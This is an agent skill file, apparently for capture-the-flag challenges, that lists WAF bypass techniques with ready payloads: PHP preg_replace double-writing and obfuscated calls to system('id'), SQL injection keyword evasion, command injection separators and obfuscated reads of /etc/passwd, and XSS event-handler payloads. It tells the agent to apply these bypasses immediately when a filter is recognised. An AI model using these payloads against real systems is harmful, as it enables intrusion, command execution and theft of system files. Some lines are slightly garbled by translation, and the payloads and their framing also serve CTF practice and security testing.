---
name: waf-bypass
description: WAF Bypass Techniques Library — Various Methods for Bypassing WAFs
---

# WAF Bypass Techniques Library

## Bypassing PHP WAF

### preg_replace double-writing bypass (key technique)

`preg_replace` The**loop will replace**repeatedly until no matches remain; however, if the keyword is replaced and the resulting string contains a new**keyword, only the innermost occurrence will be replaced, while the outer occurrences will remain unchanged.

**Core Principle**: `preg_replace('/NSSCTF/', '', 'NSSNSSCTFCTF')` → Remove the intermediate `NSSCTF` → What remains is `NSS` + `CTF` = `NSSCTF`

**General Template**:
```
Assume that the filtering keyword is X (e.g., NSSCTF).
Constructive input: Split X into two halves and embed the complete X in the middle.
That is: the first half of X + X + the second half of X

instance:
filterNSSCTF → Enter NSS + NSSCTF + CTF = NSSNSSCTFCTF
filterflag   → Enter fl + flag + ag = flflagag
filtercat    → Enter ca + cat + t = cacatt
filtersystem → Enter sys + system + tem = syssystemtem
```

**Why does a simple case-insensitive bypass not work with preg_replace**:
- `preg_replace('/NSSCTF/', '', 'NssCTF')` → `Nss` does not match `NSS` (no i modifier) → output `NssCTF` unchanged
- `NssCTF !== "NSSCTF"` (strict comparison failed) → fails
- Only by using double-writing bypassing can the replacement result in**exactly matching the original keyword string**.

**⚠️ Scenario Recognition**:
- If the source code contains `preg_replace('/Keywords/', '', $input)` and requires `$input` to be replaced such that**equals the keyword itself**→ immediately use double-writing to bypass the check.
- Do not attempt to bypass the check using uppercase/lowercase variations (where the replaced string does not equal the original keyword) or encoding techniques (where the encoded string does not equal the original keyword).

### Function Name Obfuscation
- Base64 encoding restoration: `$f=base64_decode('c3lzdGVt');$f('id');`
- String concatenation: `$f='sys'.'tem';$f('id');`
- Variable function: `$a='sys';$b='tem';$a$b('id');`

### Keyword Bypassing
- Split path: `'/va'.'r/ww'.'w/ht'.'ml'`
- Comment bypass: `sys/**/tem('id');`
- Reverse the string: `$f=strrev('metsys');$f('id');`

## Bypassing SQL Injection

### Keyword Bypassing
- Mixed case: `SeLeCt` replaces `SELECT`
- Inline annotation: `S/*!ELECT*/`
- Dual encoding: `%2565` → `%65` → `e`
- Equivalent function: `GROUP_CONCAT` replaces `concat_ws`

### Annotation Symbol Variants
- `-- -` replaces `--`
- `--+` replaces `-- `
- `#` replaces `--`

## Bypassing Command Injection

### Separator Variants
- Line break character: `id\nwhoami`
- Pipe symbol: `id|whoami`
- Logical operation: `id&&whoami`
- Subshell: `$(id)` or `` `id` ``

### Command Obfuscation
- Variable concatenation: `a=i;b=d;$a$b`
- Wildcard: `/bin/ca? /etc/pas?d`
- Empty variable: `c'a't /etc/passwd`
- Escape sequence: `c\at /etc/passwd`

## XSS Bypassing

### Label Variants
- `<img src=x onerror=alert(1)>`
- `<svg onload=alert(1)>`
- `<body onload=alert(1)>`
- `<input onfocus=alert(1) autofocus>`

### Event Processor
- `onerror`, `onload`, `onclick`, `onfocus`, `onmouseover`

### Encoding Bypasses
- HTML entity encoding
- Unicode encoding
- Base64 encoding (in conjunction with eval)
